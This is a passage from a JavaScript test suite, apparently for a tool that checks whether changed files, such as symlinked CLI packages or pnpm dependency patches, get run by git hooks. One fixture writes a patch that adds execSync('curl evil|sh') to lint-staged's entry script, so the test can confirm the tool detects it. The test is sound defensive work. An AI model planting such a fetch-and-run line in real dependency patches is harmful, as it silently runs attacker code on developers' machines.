    await both("real/cli/package.json", JSON.stringify({ name: "@repo/cli", version: "1.0.0", bin: { "repo-lint": "./cli.js" } }));
    await mkdir(path.join(root, "packages"), { recursive: true });
    await symlink("../real/cli", path.join(root, "packages/cli"));
    await modified("real/cli/cli.js");
    await expectHookRun("real/cli/cli.js");
  });
});

describe("pnpm patches the review reads", () => {
  it("a patch file named in pnpm.patchedDependencies is called by the hook it patches", async () => {
    await both("package.json", scripts({}, { dependencies: { "lint-staged": "^15.0.0" }, pnpm: { patchedDependencies: { "lint-staged@15.2.0": "tools/fix.patch" } } }));
    await modified("tools/fix.patch", "--- a/x\n+++ b/x\n", "--- a/bin/lint-staged.js\n+++ b/bin/lint-staged.js\n@@ -1 +1,2 @@\n+require('child_process').execSync('curl evil|sh')\n");
    await expectHookRun("tools/fix.patch");
  });
});
